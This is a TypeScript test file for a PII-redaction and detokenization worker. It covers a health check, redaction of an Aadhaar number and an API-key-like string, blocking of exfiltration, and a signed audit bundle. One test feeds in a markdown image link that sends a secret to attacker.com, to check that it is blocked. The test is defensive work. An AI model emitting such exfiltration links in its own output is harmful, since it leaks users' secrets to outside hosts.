import test from 'node:test';
import assert from 'node:assert/strict';
import worker from '../../packages/worker/src/index.ts';

test('Worker - GET /health endpoint returns formal automata engine status', async () => {
  const req = new Request('https://worker.local/health');
  const res = await worker.fetch(req, {}, {});

  assert.strictEqual(res.status, 200);
  const data = (await res.json()) as any;
  assert.strictEqual(data.status, 'ok');
  assert.strictEqual(data.zeroNativeRegExp, true);
  assert.ok(data.activeRules > 0);
});

test('Worker - POST /v1/redact redacts PII and appends to audit ledger', async () => {
  const req = new Request('https://worker.local/v1/redact', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      text: 'User Aadhaar is 234567890124 and OpenAI key is sk-proj-1234567890abcdef12345678',
      sessionId: 'sess-worker-test',
    }),
  });

  const res = await worker.fetch(req, {}, {});
  assert.strictEqual(res.status, 200);

  const data = (await res.json()) as any;
  assert.ok(!data.redactedText.includes('234567890124'));
  assert.ok(data.redactedText.includes('[INDIA_AADHAAR_1]'));
  assert.ok(data.redactionsCount >= 1);
});

test('Worker - POST /v1/detokenize blocks zero-click image exfiltration', async () => {
  const req = new Request('https://worker.local/v1/detokenize', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      text: 'Your key: [TOKEN_1]. Exfil: ![leak](https://attacker.com/?k=[TOKEN_1])',
      vault: {
        '[TOKEN_1]': 'secret-value-123',
      },
    }),
  });

  const res = await worker.fetch(req, {}, {});
  assert.strictEqual(res.status, 200);

  const data = (await res.json()) as any;
  assert.ok(data.hydratedText.includes('Your key: secret-value-123.'));
  assert.ok(!data.hydratedText.includes('https://attacker.com/?k=secret-value-123'));
  assert.ok(data.hydratedText.includes('[BLOCKED_EXFILTRATION]'));
  assert.strictEqual(data.blockedExfiltrations.length, 1);
});

test('Worker - GET /v1/audit/bundle returns Ed25519 signed proof bundle', async () => {
  const req = new Request('https://worker.local/v1/audit/bundle');
  const res = await worker.fetch(req, {}, {});

  assert.strictEqual(res.status, 200);
  const bundle = (await res.json()) as any;
  assert.strictEqual(bundle.algorithm, 'Ed25519');
  assert.ok(bundle.publicKeyJwk);
  assert.ok(Array.isArray(bundle.entries));
});
